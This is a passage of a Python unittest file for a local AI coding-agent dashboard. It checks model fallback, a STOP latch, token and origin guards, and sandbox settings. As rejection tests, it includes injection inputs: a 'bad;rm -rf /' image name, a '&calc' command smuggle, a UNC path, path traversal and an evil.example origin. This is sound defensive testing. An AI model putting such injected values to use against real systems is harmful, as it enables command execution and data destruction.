                branch="test", base_ref="main", base_sha="test", use_worktree=False,
                worktree_gitdir=None, extra_env={}, policy=qwen_team.load_policy(),
                stop_latch_path=path/"STOP",
                state={"qwen_fallbacks": {"coder": "qwen3.8-27b"}, "plan": {"allowed_files": []}},
            )
            with (
                mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
                mock.patch.object(qwen_team, "_prewarm_profile", side_effect=[RuntimeError("secret from runtime"), "Qwen3.8-27B"]) as prewarm,
                mock.patch.object(qwen_agent, "run_coding_task", return_value={"summary":"done", "files_changed":[]}) as agent,
            ):
                qwen_team.stage_code(ctx, 1)
                self.assertEqual([c.args[1] for c in prewarm.call_args_list], ["qwen3.8-flash-next", "qwen3.8-27b"])
                self.assertEqual(agent.call_args.kwargs["model_profile"], "qwen3.8-27b")
                latest = ctx.state["timeline"][-1]
                self.assertEqual(latest["model"], "Qwen3.8-27B")
                self.assertIn("Used approved backup", latest["fallback_reason"])
                self.assertNotIn("secret", json.dumps(latest))

            with (
                mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
                mock.patch.object(qwen_team, "_prewarm_profile", return_value="Qwen3.8-Flash-Next") as prewarm,
                mock.patch.object(qwen_agent, "run_coding_task", side_effect=RuntimeError("agent execution failed")),
            ):
                with self.assertRaisesRegex(RuntimeError, "execution failed"):
                    qwen_team.stage_code(ctx, 2)
                prewarm.assert_called_once_with(ctx, "qwen3.8-flash-next")

            with (
                mock.patch.object(qwen_agent, "is_profile_installed", return_value=True),
                mock.patch.object(qwen_team, "_prewarm_profile", side_effect=RuntimeError("private error")) as prewarm,
            ):
                with self.assertRaisesRegex(qwen_team.StagePauseError, "Approved backup .* could not start"):
                    qwen_team.stage_code(ctx, 3)
                self.assertEqual([c.args[1] for c in prewarm.call_args_list], ["qwen3.8-flash-next", "qwen3.8-27b"])
                self.assertEqual(ctx.state["status"], "paused")
                self.assertNotIn("private error", json.dumps(ctx.state))

    def test_explicit_choice_pauses_without_silently_falling_back(self) -> None:
        ctx = mock.Mock()
        ctx.state = {"qwen_models": {"coder": "qwen3.8-27b"}}
        with mock.patch.object(qwen_team, "_prewarm_profile", side_effect=RuntimeError("not ready")) as prewarm:
            with self.assertRaisesRegex(qwen_team.StagePauseError, "Selected coder model"):
                qwen_team.stage_code(ctx, 1)
        prewarm.assert_called_once_with(ctx, "qwen3.8-27b")
        self.assertEqual(ctx.state["status"], "paused")


class TestWebUISecurity(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="qwen_ui_test_"))
        self.lock_path = self.tmp / ".gpu.lock"
        self.stop_path = self.tmp / "STOP"
        self.recent_path = self.tmp / ".recent.json"
        self.policy_path = self.tmp / "policy.json"
        self.context_path = self.tmp / "llama-swap.yaml"
        self.context_path.write_bytes(qwen_team_ui.LLAMA_SWAP_CONFIG.read_bytes())
        self.token = "test-secret-token-123456"
        self.srv = qwen_team_ui.create_server(
            host="127.0.0.1",
            port=0,
            token=self.token,
            lock_path=self.lock_path,
            stop_latch_path=self.stop_path,
            recent_runs_path=self.recent_path,
            policy_path=self.policy_path,
            context_path=self.context_path,
        )
        self.port = self.srv.server_address[1]
        self.base = f"http://127.0.0.1:{self.port}"
        self.thread = threading.Thread(target=self.srv.serve_forever, daemon=True)
        self.thread.start()

    def tearDown(self) -> None:
        self.srv.shutdown()
        self.srv.server_close()
        self.thread.join(timeout=3)
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_context_settings_write_only_the_selected_profile_and_validate(self) -> None:
        url = f"{self.base}/api/qwen-contexts"
        headers = {"Content-Type": "application/json", "X-Qwen-Token": self.token, "Origin": self.base}
        original = self.context_path.read_bytes()
        code, body = _no_proxy_request(url)
        self.assertEqual(code, 200)
        config = json.loads(body)
        self.assertIn("qwen3.8-flash-next", config["values"])
        updated = {"revision": config["revision"], "values": {"qwen3.8-flash-next": 98_304}}
        code, _ = _no_proxy_request(url, method="POST", body=updated)
        self.assertEqual(code, 403)
        invalid = {"revision": config["revision"], "values": {"qwen3.8-flash-next": True}}
        code, _ = _no_proxy_request(url, method="POST", headers=headers, body=invalid)
        self.assertEqual(code, 400)
        with mock.patch.object(qwen_team_ui, "_validate_swap_config", side_effect=ValueError("Rejected")):
            code, _ = _no_proxy_request(url, method="POST", headers=headers, body=updated)
        self.assertEqual(code, 400)
        self.assertEqual(self.context_path.read_bytes(), original)

        def check_candidate(path: Path) -> None:
            self.assertNotEqual(path, self.context_path)
            self.assertEqual(self.context_path.read_bytes(), original)
            self.assertEqual(qwen_team_ui._context_config(path)[1]["values"]["qwen3.8-flash-next"], 98_304)

        with mock.patch.object(qwen_team_ui, "_validate_swap_config", side_effect=check_candidate) as validate:
            code, body = _no_proxy_request(url, method="POST", headers=headers, body=updated)
            validate.assert_called_once()
        self.assertEqual(code, 200)
        self.assertEqual(json.loads(body)["values"], {**config["values"], "qwen3.8-flash-next": 98_304})
        start, end = qwen_team_ui._context_slots(original.decode("utf-8"))["qwen3.8-flash-next"]
        before = original.decode("utf-8")
        self.assertEqual(self.context_path.read_bytes(), (before[:start] + "98304" + before[end:]).encode("utf-8"))
        code, _ = _no_proxy_request(url, method="POST", headers=headers, body=updated)
        self.assertEqual(code, 409)

    def test_run_details_distinguish_verified_failed_and_missing_qa(self) -> None:
        rid = "qa-evidence"
        run_dir = self.tmp / ".qwen-team" / "runs" / rid
        run_dir.mkdir(parents=True)
        qwen_team.atomic_write_json(run_dir / "state.json", {"timeline": [{"stage": "test_attempt_10", "model": "Actual QA model"}]})
        qwen_team.atomic_write_json(run_dir / "test_report_attempt_2.json", {
            "passed": False, "verification_status": "failed", "error_output": "Expected 42, got 41",
            "test_evidence": {"tests_executed": 3, "runner_detected": "unittest"},
        })
        qwen_team.atomic_write_json(run_dir / "test_report_attempt_10.json", {
            "passed": True, "verification_status": "verified", "tests_executed": 4, "model": "Actual QA model",
        })
        qwen_team.atomic_write_json(run_dir / "codex_result.json", {
            "validation_passed": True, "verification_status": "verified", "tests_executed": 0,
        })
        (run_dir / "audit.jsonl").write_text('{"event":"valid"}\n{"event":', encoding="utf-8")
        url = f"{self.base}/api/runs/{rid}?cwd={urllib.parse.quote(str(self.tmp))}"
        self.assertEqual(_no_proxy_request(url)[0], 403)
        code, payload = _no_proxy_request(url, headers={"X-Qwen-Token": self.token})
        self.assertEqual(code, 200)
        data = json.loads(payload)
        self.assertEqual(data["state"]["timeline"][0]["model"], "Actual QA model")
        self.assertEqual(data["audit_tail"], [{"event": "valid"}])
        after, passed, failed = data["qa_reports"]
        self.assertEqual(after["status"], "unverified")
        self.assertEqual((passed["label"], passed["status"], passed["verified_count"]), ("QA attempt 10", "verified", 4))
        self.assertEqual((failed["status"], failed["verified_count"], failed["observed_count"]), ("failed", 0, 3))
        self.assertIn("Expected 42", failed["output"])

    def test_project_preview_and_start_guard(self):
        repo = self.tmp.resolve() / "isolated-project"
        repo.mkdir()
        (repo / ".git").mkdir()
        spec = {"project": "isolated-pilot", "base": "a" * 40, "model": "qwen3.8-27b",
                "steps": [{"id": "one", "task": "Fix simple addition",
                           "allowed_files": ["demo.py"], "minimum_tests": 1,
                           "validation_command": "python -m unittest -v"}]}
        qwen_team.atomic_write_json(repo / "milestones.json", spec)
        qwen_team.atomic_write_json(self.recent_path, [{"repo_dir": str(repo)}])
        headers = {"Content-Type": "application/json", "X-Qwen-Token": self.token, "Origin": self.base}
        preview = f"{self.base}/api/projects/detail?cwd={urllib.parse.quote(str(repo))}"
        self.assertEqual(_no_proxy_request(preview)[0], 403)
        code, raw = _no_proxy_request(preview, headers=headers)
        self.assertEqual(code, 200, raw)
        view = json.loads(raw)
        self.assertEqual(view["steps"][0]["status"], "pending")
        self.assertEqual(view["steps"][0]["allowed_files"], ["demo.py"])
        code, raw = _no_proxy_request(f"{self.base}/api/projects/recent", headers=headers)
        self.assertEqual(json.loads(raw)["roots"], [str(repo)])
        endpoint = f"{self.base}/api/projects/start"
        def start(digest):
            return _no_proxy_request(endpoint, method="POST", headers=headers,
                body={"cwd": str(repo), "manifest_sha256": digest})
        with mock.patch.object(qwen_team_ui.subprocess, "Popen") as popen:
            popen.return_value.poll.return_value = None
            self.assertEqual(start("wrong")[0], 409)
            popen.assert_not_called()
            self.stop_path.touch()
            self.assertEqual(start(view["manifest_sha256"])[0], 423)
            self.stop_path.unlink()
            code, raw = start(view["manifest_sha256"])
            self.assertEqual(code, 202, raw)
            self.assertTrue(json.loads(raw)["active"])
            self.assertEqual(start(view["manifest_sha256"])[0], 409)
            popen.assert_called_once()
            args = popen.call_args.args[0]
            self.assertTrue(args[2].endswith("qwen_milestones.py"))
            self.assertEqual(args[-2:], ["--expect-sha", view["manifest_sha256"]])


    def test_project_recovery_after_dashboard_restart_is_opt_in_and_one_shot(self):
        repo = self.tmp.resolve() / "resume-project"
        (repo / ".git").mkdir(parents=True)
        spec = {"project": "resume-pilot", "base": "b" * 40, "steps": [
            {"id": "one", "task": "Local fixture", "allowed_files": ["demo.py"],
             "minimum_tests": 1, "validation_command": "python -m unittest -v"}]}
        manifest = repo / "milestones.json"
        qwen_team.atomic_write_json(manifest, spec)
        data, _ = qwen_team_ui.qwen_project_dashboard.read_project(str(repo))
        headers = {"Content-Type": "application/json", "X-Qwen-Token": self.token, "Origin": self.base}
        with mock.patch.object(qwen_team_ui.subprocess, "Popen") as popen:
            popen.return_value.poll.return_value = None
            code, raw = _no_proxy_request(f"{self.base}/api/projects/start", method="POST", headers=headers,
                body={"cwd": str(repo), "manifest_sha256": data["manifest_sha256"], "auto_resume": True})
            self.assertEqual(code, 202, raw)
            self.assertTrue(json.loads(raw)["recovery_armed"])
        fresh = qwen_team_ui.create_server(port=0, recent_runs_path=self.recent_path, stop_latch_path=self.stop_path,
                                         lock_path=self.tmp / "recovery-gpu.lock")
        try:
            entry = fresh.read_project_recovery()
            self.assertTrue(entry["armed"])
            self.assertNotEqual(entry["owner"], fresh.project_dashboard_instance)
            with (mock.patch.object(qwen_team_ui.qwen_agent, "is_llama_swap_running", return_value=False) as local,
                  mock.patch.object(qwen_team_ui.qwen_agent, "check_docker_sandbox", return_value={"ok": False}) as docker,
                  mock.patch.object(fresh, "spawn_project") as spawn):
                self.assertFalse(fresh.try_project_recovery())
                local.return_value = True
                self.assertFalse(fresh.try_project_recovery())
                self.assertTrue(fresh.read_project_recovery()["armed"])
                docker.return_value = {"ok": True}
                with mock.patch.object(qwen_team_ui.qwen_project_dashboard, "project_worker_idle", return_value=False):
                    self.assertFalse(fresh.try_project_recovery())
                self.stop_path.touch()
                self.assertFalse(fresh.try_project_recovery())
                self.stop_path.unlink()
                self.assertFalse(fresh.try_project_recovery())
                self.assertFalse(fresh.read_project_recovery()["armed"])
                fresh.save_project_recovery(entry)
                spec["steps"][0]["task"] = "Changed after approval"
                qwen_team.atomic_write_json(manifest, spec)
                self.assertFalse(fresh.try_project_recovery())
                self.assertFalse(fresh.read_project_recovery()["armed"])
                spawn.assert_not_called()
                spec["steps"][0]["task"] = "Local fixture"
                qwen_team.atomic_write_json(manifest, spec)
                fresh.save_project_recovery(entry)
                self.assertTrue(fresh.try_project_recovery())
                self.assertFalse(fresh.try_project_recovery())
                spawn.assert_called_once()
                self.assertFalse(fresh.read_project_recovery()["armed"])
        finally:
            fresh.server_close()

    def test_context_poll_returns_latest_numeric_timeline_without_other_artifacts(self):
        rid = "context-sample"
        run_dir = self.tmp / ".qwen-team" / "runs" / rid
        run_dir.mkdir(parents=True)
        url = f"{self.base}/api/runs/{rid}?cwd={urllib.parse.quote(str(self.tmp))}&view=context"
        self.assertEqual(_no_proxy_request(url)[0], 403)
        for used in (5000, 8300):
            qwen_team.atomic_write_json(run_dir / "state.json", {
                "attempt_evidence_required": True, "task": "private-task-not-needed",
                "timeline": [{"stage": "code_attempt_1", "started_at": "2026-12-18T08:20:00Z",
                              "context": {"prompt_tokens": used, "slot_tokens": 65536},
                              "fallback_reason": "other-metadata-not-needed"}],
            })
            code, payload = _no_proxy_request(url, headers={"X-Qwen-Token": self.token})
            data = json.loads(payload)
            self.assertEqual(code, 200)
            self.assertEqual(set(data), {"timeline", "runner_owned"})
            self.assertTrue(data["runner_owned"])
            self.assertEqual(data["timeline"][0]["context"]["prompt_tokens"], used)
            self.assertNotIn("fallback_reason", data["timeline"][0])

    def test_run_search_matches_qa_failures_and_files_without_loading_other_repos(self) -> None:
        rid = "lookup-fixture"
        runs = self.tmp / ".qwen-team" / "runs"
        run = runs / rid
        run.mkdir(parents=True)
        qwen_team.atomic_write_json(self.recent_path, [
            {"run_id": rid, "repo_dir": str(self.tmp), "task": "Fix export totals", "stage": "review", "status": "completed"},
            {"run_id": "../invalid", "repo_dir": str(self.tmp), "task": "secret untracked"},
        ])
        qwen_team.atomic_write_json(run / "state.json", {"timeline": [{"stage": "coder"}, {"stage": "triage"}]})
        qwen_team.atomic_write_json(run / "plan.json", {"allowed_files": ["app/export.py"]})
        qwen_team.atomic_write_json(run / "test_report_attempt_1.json", {
            "passed": False, "verification_status": "failed", "error_output": "ValueError: expected 42, got 41",
            "new_test_files": ["tests/test_export.py"], "test_evidence": {},
        })
        qwen_team.atomic_write_json(run / "test_report_attempt_2.json", {
            "passed": True, "verification_status": "verified", "tests_executed": 4,
        })
        (run / "audit.jsonl").write_text('{"files_changed":["app/totals.py"]}\n', encoding="utf-8")
        url = f"{self.base}/api/run-search"
        headers = {"X-Qwen-Token": self.token}
        def search(query: str) -> list:
            code, payload = _no_proxy_request(url + "?" + urllib.parse.urlencode({"q": query}), headers=headers)
            self.assertEqual(code, 200)
            return json.loads(payload)["matches"]

        self.assertEqual(_no_proxy_request(url + "?q=failed")[0], 403)
        self.assertEqual(_no_proxy_request(url + "?q=" + "d" * 201, headers=headers)[0], 400)
        self.assertEqual(search("FAILED export")[0]["qa"], "qa-1")
        self.assertEqual(search("ValueError expected")[0]["qa"], "qa-1")
        self.assertEqual(search("tests/test_export.py")[0]["qa"], "qa-1")
        self.assertEqual(search("passed export")[0]["qa"], "qa-2")
        for query in ("totals triage", "app/export.py", "app/totals.py"):
            result = search(query)
            self.assertEqual(result[0]["run"]["run_id"], rid)
            self.assertNotIn("qa", result[0])
        self.assertEqual(search("secret untracked"), [])
        self.assertEqual(search("unfound"), [])

    def test_ui_keeps_safety_controls_outside_settings(self) -> None:
        code, html = _no_proxy_request(f"{self.base}/")
        self.assertEqual(code, 200)
        sidebar = html.split("</aside>", 1)[0]
        self.assertIn('id="searchButton"', sidebar)
        self.assertNotIn('id="runSearch"', sidebar)
        search = html.split('<dialog id="searchDialog"', 1)[1].split('</dialog>', 1)[0]
        self.assertIn('id="runSearch"', search)
        self.assertIn('id="searchResults"', search)
        main, settings = html.split('<dialog id="settingsDialog"', 1)
        settings = settings.split("</dialog>", 1)[0]
        for control in ('id="settingsButton"', 'id="taskInput"', 'id="runSearch"', 'id="runsBody"', 'id="repoChip"', 'id="sandboxChip"', 'id="startAvailability"', "Emergency STOP"):
            self.assertIn(control, main)
        for chip in ("planner", "coder", "tester", "reviewer", "codex"):
            self.assertIn(f'id="{chip}Chip"', main)
        self.assertIn('aria-label="Models for this run"', main)
        self.assertIn('aria-controls="runPanel" aria-expanded="false"', main)
        for handle, target in (("resizeSidebar", "sidebar"), ("resizeRunPanel", "runPanel")):
            self.assertIn(f'id="{handle}" role="separator"', main)
            self.assertIn(f'aria-controls="{target}" aria-orientation="vertical" tabindex="0"', main)
        self.assertIn('id="collapseSidebar"', sidebar)
        self.assertIn('id="expandSidebar"', main)
        self.assertNotIn('id="detailCard"', main.split('</main>', 1)[0])
        self.assertIn('<aside id="runPanel" class="run-inspector"', main.split('</main>', 1)[1])
        self.assertIn('id="codexChip" onclick="openSettings(\'enableCodexChk\')" data-off', main)
        for control in ('id="cwdInput"', 'id="qwenCoder"', 'id="sandboxForm"', 'id="enableCodexChk"', 'id="enablePrChk"'):
            self.assertIn(control, settings)
            self.assertNotIn(control, main)

    def test_ui_lists_local_profiles_and_forwards_selected_models(self) -> None:
        headers = {"Content-Type": "application/json", "X-Qwen-Token": self.token, "Origin": self.base}
        code, html = _no_proxy_request(f"{self.base}/")
        self.assertEqual(code, 200)
        for label in ("qwenPlanner", "qwenCoder", "qwenTester", "qwenReviewer"):
            self.assertIn(f'id="{label}"', html)
            self.assertIn(f'id="{label}Backup"', html)
        selection = {"planner": "qwen3.8-27b", "coder": "qwen4"}
        backup = {"coder": "qwen3.8-27b"}
        valid = {"cwd": str(self.tmp), "task": "test", "qwen_models": selection, "qwen_fallbacks": backup}
        path = f"{self.base}/api/runs"
        code, _ = _no_proxy_request(path, method="POST", body=valid)
        self.assertEqual(code, 403)
        with mock.patch.object(qwen_agent, "is_profile_installed", side_effect=lambda p: p != "qwen3.8-flash-next"):
            code, body = _no_proxy_request(f"{self.base}/api/qwen-models")
            self.assertEqual(code, 200)
            catalog = json.loads(body)
            self.assertIn("Flash-Next", catalog["defaults"]["coder"])
            self.assertEqual([m["id"] for m in catalog["models"] if not m["installed"]], ["qwen3.8-flash-next"])
            for invalid in ({"coder": "illegal"}, {"coder": "qwen3.8-flash-next"}, ["qwen4"]):
                code, _ = _no_proxy_request(path, method="POST", headers=headers, body={**valid, "qwen_models": invalid, "qwen_fallbacks": {}})
                self.assertEqual(code, 400)

            proc = mock.Mock(pid=404, returncode=0)
            proc.communicate.return_value = (b"", b"")
            with (
                mock.patch.object(self.srv, "launch_lock", threading.Lock()),
                mock.patch.object(qwen_team_ui.QwenTeamUIHandler, "_is_busy", return_value=False),
                mock.patch.object(qwen_team, "resolve_python_exe", return_value="python"),
                mock.patch.object(qwen_team_ui.subprocess, "Popen", return_value=proc) as popen,
                mock.patch.object(qwen_team_ui.QwenTeamUIHandler, "_watch_launched_run"),
            ):
                code, body = _no_proxy_request(path, method="POST", headers=headers, body=valid)
            self.assertEqual(code, 202)
            argv=popen.call_args.args[0]
            self.assertEqual(json.loads(argv[argv.index("--qwen-models")+1]), selection)
            self.assertEqual(json.loads(argv[argv.index("--qwen-fallbacks")+1]), backup)
            self.assertEqual(json.loads(body)["qwen_fallbacks"], backup)
            self.assertIn("--local-only", argv)
            self.assertIn("--no-pr", argv)
            self.assertEqual(json.loads(body)["qwen_models"], selection)

    def test_ui_status_and_csrf_token_and_unc_guards(self) -> None:
        with (
            mock.patch.object(qwen_agent, "_query_gpu_vram", return_value={"gpu": "MockGPU", "used_mib": 100, "free_mib": 30000, "total_mib": 32760}),
            mock.patch.object(qwen_agent, "get_llama_swap_running_models", return_value=["Qwen4-35B-A3B"]),
            mock.patch.object(qwen_team, "resolve_gh_exe") as gh_mock,
        ):
            code, html = _no_proxy_request(f"{self.base}/")
            self.assertEqual(code, 200)
            self.assertIn(self.token, html)
            self.assertIn('id="enableCodexChk"', html)
            self.assertIn('id="enablePrChk"', html)
            self.assertNotIn('id="localOnlyChk"', html)

            code, body = _no_proxy_request(f"{self.base}/api/status")
            self.assertEqual(code, 200)
            data = json.loads(body)
            self.assertTrue(data["llama_swap_running"])
            self.assertFalse(data["stop_latch"])
            gh_mock.assert_not_called()  # GET /api/status NEVER calls gh auth status

        # UNC path in query rejected
        code, _ = _no_proxy_request(f"{self.base}/api/runs/abc?cwd=%5C%5Cevil%5Cshare", headers={"X-Qwen-Token": self.token})
        self.assertEqual(code, 400)

        # Bad codex_model with cmd metacharacters rejected
        code, _ = _no_proxy_request(
            f"{self.base}/api/runs",
            method="POST",
            headers={"Content-Type": "application/json", "X-Qwen-Token": self.token, "Origin": self.base},
            body={"cwd": str(self.tmp), "task": "hi", "codex_model": "gpt-6.2-sol&calc"},
        )
        self.assertEqual(code, 400)

        # Path traversal run_id in resume rejected
        code, _ = _no_proxy_request(
            f"{self.base}/api/runs/..%2Fevil/resume",
            method="POST",
            headers={"Content-Type": "application/json", "X-Qwen-Token": self.token, "Origin": self.base},
            body={"cwd": str(self.tmp)},
        )
        self.assertEqual(code, 400)

        # POST /api/stop without X-Qwen-Token -> 403
        code, _ = _no_proxy_request(
            f"{self.base}/api/stop",
            method="POST",
            headers={"Content-Type": "application/json"},
            body={},
        )
        self.assertEqual(code, 403)

        # POST /api/stop with cross-origin Origin -> 403
        code, _ = _no_proxy_request(
            f"{self.base}/api/stop",
            method="POST",
            headers={
                "Content-Type": "application/json",
                "X-Qwen-Token": self.token,
                "Origin": "https://evil.example",
            },
            body={},
        )
        self.assertEqual(code, 403)

        # POST /api/stop with valid token + application/json -> 200
        code, body = _no_proxy_request(
            f"{self.base}/api/stop",
            method="POST",
            headers={
                "Content-Type": "application/json",
                "X-Qwen-Token": self.token,
                "Origin": self.base,
            },
            body={},
        )
        self.assertEqual(code, 200)
        self.assertTrue(self.stop_path.exists())

        # DELETE /api/stop with valid token + application/json -> 200
        code, body = _no_proxy_request(
            f"{self.base}/api/stop",
            method="DELETE",
            headers={
                "Content-Type": "application/json",
                "X-Qwen-Token": self.token,
                "Origin": self.base,
            },
            body={},
        )
        self.assertEqual(code, 200)
        self.assertFalse(self.stop_path.exists())

    def test_stop_blocks_start_resume_and_queue_until_cleared(self) -> None:
        headers = {"Content-Type": "application/json", "X-Qwen-Token": self.token, "Origin": self.base}
        def call(path: str, body: dict, method: str = "POST") -> tuple[int, dict]:
            code, response = _no_proxy_request(f"{self.base}{path}", method=method, headers=headers, body=body)
            return code, json.loads(response)

        self.assertEqual(call("/api/stop", {}), (200, {"stop_latch": True}))
        self.assertTrue(self.stop_path.exists())
        with mock.patch("subprocess.Popen") as popen:
            for path, params in (
                ("/api/runs", {"task": "dashboard stop test"}),
                ("/api/runs/20261218-080000-abcdef/resume", {}),
                ("/api/queue", {"queue_file": "queue.jsonl"}),
            ):
                with self.subTest(path=path):
                    code, body = call(path, {"cwd": str(self.tmp), **params})
                    self.assertEqual(code, 423)
                    self.assertIn("Clear STOP", body["error"])
            popen.assert_not_called()
            self.assertFalse(self.recent_path.exists())
            self.assertEqual(call("/api/stop", {}, method="DELETE"), (200, {"stop_latch": False}))
            self.assertFalse(self.stop_path.exists())
            popen.return_value.pid = 1234
            code, _ = call("/api/queue", {"cwd": str(self.tmp), "queue_file": "queue.jsonl"})
            self.assertEqual(code, 202)
            popen.assert_called_once()

    def test_launch_watcher_preserves_intentional_paused_status(self) -> None:
        rid = "expected-paused"
        self.recent_path.write_text(json.dumps([{"run_id":rid,"status":"paused","error":"Backup not ready"}]), encoding="utf-8")
        proc = mock.Mock(returncode=1)
        proc.communicate.return_value = (json.dumps({"run_id":rid,"status":"paused","reason":"Backup not ready"}).encode(), b"")
        qwen_team_ui.QwenTeamUIHandler._watch_launched_run(
            proc, rid, str(self.tmp), "test backup", self.recent_path,
        )
        [recent] = json.loads(self.recent_path.read_text(encoding="utf-8"))
        self.assertEqual(recent["status"], "paused")
        self.assertEqual(recent["error"], "Backup not ready")

    def test_ui_launch_defaults_local_only_no_pr_and_records_preflight_failure(self) -> None:
        launched_cmds: list[list[str]] = []

        class FakeFailingProc:
            def __init__(self, cmd: list[str]) -> None:
                self.pid = 42424
                self.returncode = 1
                launched_cmds.append(cmd)

            def poll(self) -> int:
                return 1

            def communicate(self) -> tuple[bytes, bytes]:
                payload = json.dumps({"status": "failed", "error": "Preflight doctor failed: Workspace is not a git repository"})
                return payload.encode("utf-8"), b""

        with mock.patch("subprocess.Popen", side_effect=lambda cmd, **kw: FakeFailingProc(cmd)):
            code, body = _no_proxy_request(
                f"{self.base}/api/runs",
                method="POST",
                headers={"Content-Type": "application/json", "X-Qwen-Token": self.token, "Origin": self.base},
                body={"cwd": str(self.tmp), "task": "test preflight fail"},
            )
        self.assertEqual(code, 202)
        resp = json.loads(body)
        self.assertTrue(resp["local_only"])
        self.assertTrue(resp["no_pr"])
        self.assertEqual(len(launched_cmds), 1)
        self.assertIn("--local-only", launched_cmds[0])
        self.assertIn("--no-pr", launched_cmds[0])
        self.assertNotIn("--enable-codex", launched_cmds[0])
        self.assertNotIn("--enable-pr", launched_cmds[0])

        # Wait briefly for watcher thread to update recent_runs_path
        import time as _time

        for _ in range(20):
            if self.recent_path.exists():
                items = json.loads(self.recent_path.read_text(encoding="utf-8"))
                if items and items[0].get("status") == "failed":
                    break
            _time.sleep(0.05)

        items = json.loads(self.recent_path.read_text(encoding="utf-8"))
        self.assertEqual(items[0]["run_id"], resp["run_id"])
        self.assertEqual(items[0]["status"], "failed")
        self.assertIn("not a git repository", items[0]["error"])

    def test_ui_configures_only_a_ready_local_docker_image(self) -> None:
        headers = {"Content-Type": "application/json", "X-Qwen-Token": self.token, "Origin": self.base}
        endpoint = f"{self.base}/api/sandbox"

        code, html = _no_proxy_request(f"{self.base}/")
        self.assertEqual(code, 200)
        self.assertIn('id="sandboxImage"', html)
        self.assertIn('id="btnSandboxOs"', html)
        self.assertIn('id="btnSandboxDocker"', html)

        for runner, image in (("podman", ""), ("docker", ""), ("docker", ["bad"])):
            with self.subTest(runner=runner, image=image):
                code, _ = _no_proxy_request(
                    endpoint, method="POST", headers=headers, body={"runner": runner, "docker_image": image},
                )
                self.assertEqual(code, 400)
        self.assertFalse(self.policy_path.exists())

        req = {"runner": "docker", "docker_image": "local-test:approved"}
        code, _ = _no_proxy_request(endpoint, method="POST", body=req)
        self.assertEqual(code, 403)
        self.assertFalse(self.policy_path.exists())

        with mock.patch.object(qwen_agent, "check_docker_sandbox", return_value={"ok": True}) as check:
            code, body = _no_proxy_request(endpoint, method="POST", headers=headers, body=req)
        self.assertEqual(code, 200)
        sandbox = json.loads(body)["sandbox"]
        self.assertEqual(sandbox["runner"], "docker")
        self.assertEqual(sandbox["docker_image"], "local-test:approved")
        check.assert_called_once_with(sandbox)
        self.assertEqual(json.loads(self.policy_path.read_text(encoding="utf-8"))["sandbox"], sandbox)

        with (
            mock.patch.object(qwen_agent, "_query_gpu_vram", return_value={}),
            mock.patch.object(qwen_agent, "get_llama_swap_running_models", return_value=[]),
        ):
            code, body = _no_proxy_request(f"{self.base}/api/status")
        self.assertEqual(code, 200)
        self.assertEqual(json.loads(body)["sandbox"], req)

        with mock.patch.object(qwen_team, "run_doctor", return_value={"ok": True}) as doctor:
            code, _ = _no_proxy_request(
                f"{self.base}/api/doctor", method="POST", headers=headers, body={"cwd": str(self.tmp)},
            )
        self.assertEqual(code, 200)
        self.assertEqual(doctor.call_args.kwargs["policy"]["sandbox"], sandbox)

        # Failed Docker image updates cannot replace a working image.
        with mock.patch.object(qwen_agent, "check_docker_sandbox", return_value={"ok": False, "error": "image missing"}):
            code, body = _no_proxy_request(
                endpoint, method="POST", headers=headers, body={"runner": "docker", "docker_image": "missing:latest"},
            )
        self.assertEqual(code, 400)
        self.assertIn("image missing", body)
        self.assertEqual(json.loads(self.policy_path.read_text(encoding="utf-8"))["sandbox"], sandbox)

        # Switching back to OS sandbox succeeds and keeps docker_image intact.
        code, body = _no_proxy_request(endpoint, method="POST", headers=headers, body={"runner": "os"})
        self.assertEqual(code, 200)
        sbx_os = json.loads(body)["sandbox"]
        self.assertEqual(sbx_os["runner"], "os")
        self.assertEqual(sbx_os["docker_image"], "local-test:approved")

        # Reject malformed docker_image even when runner is 'os'.
        code, _ = _no_proxy_request(endpoint, method="POST", headers=headers, body={"runner": "os", "docker_image": "bad;rm -rf /"})
        self.assertEqual(code, 400)

        # Toggling back to 'docker' without resending docker_image reuses saved image.
        with mock.patch.object(qwen_agent, "check_docker_sandbox", return_value={"ok": True}) as check2:
            code, body = _no_proxy_request(endpoint, method="POST", headers=headers, body={"runner": "docker"})
        self.assertEqual(code, 200)
        sbx_dk = json.loads(body)["sandbox"]
        self.assertEqual(sbx_dk["runner"], "docker")
        self.assertEqual(sbx_dk["docker_image"], "local-test:approved")
        check2.assert_called_once_with(sbx_dk)


if __name__ == "__main__":
    unittest.main()
